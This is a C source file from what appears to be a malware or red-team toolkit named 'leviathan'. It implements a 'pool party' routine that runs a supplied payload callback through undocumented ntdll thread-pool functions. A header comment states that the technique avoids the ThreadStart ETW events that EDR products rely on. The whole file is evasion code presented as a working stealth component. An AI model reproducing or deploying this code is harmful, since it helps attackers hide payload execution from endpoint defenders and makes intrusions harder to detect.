#include "../include/leviathan.h"
/*
 * pool_party_inject.c — schedule payload inside the process's existing
 * thread pool via TpAllocWork / TpPostWork. No new thread is created —
 * bypasses ThreadStart ETW events that EDR keys on.
 */
typedef VOID(NTAPI*PTP_WORK_CALLBACK)(PTP_CALLBACK_INSTANCE,PVOID,PTP_WORK);
typedef PTP_POOL(NTAPI*pTpAllocPool)(VOID, PVOID);
typedef void(NTAPI*pTpAllocWork)(PTP_WORK*,PTP_WORK_CALLBACK,PVOID,PTP_CALLBACK_ENVIRON);
typedef void(NTAPI*pTpPostWork)(PTP_WORK);
typedef void(NTAPI*pTpReleaseWork)(PTP_WORK);
typedef void(NTAPI*pTpReleasePool)(PTP_POOL);
void lv_stealth5_pool_party(void(*fn)(void*),void*ctx){
 HMODULE ntdll=GetModuleHandleA("ntdll.dll");
 pTpAllocPool allocPool=(pTpAllocPool)GetProcAddress(ntdll,"TpAllocPool");
 pTpAllocWork allocWork=(pTpAllocWork)GetProcAddress(ntdll,"TpAllocWork");
 pTpPostWork postWork=(pTpPostWork)GetProcAddress(ntdll,"TpPostWork");
 pTpReleaseWork relWork=(pTpReleaseWork)GetProcAddress(ntdll,"TpReleaseWork");
 pTpReleasePool relPool=(pTpReleasePool)GetProcAddress(ntdll,"TpReleasePool");
 if(!allocPool||!allocWork||!postWork)return;
 PTP_POOL pool=allocPool(0,0);
 TP_CALLBACK_ENVIRON env;InitializeThreadpoolEnvironment(&env);
 SetThreadpoolCallbackPool(&env,pool);
 PTP_WORK work=0;
 allocWork(&work,(PTP_WORK_CALLBACK)fn,ctx,&env);
 postWork(work);
 relWork(work);
 relPool(pool);
}
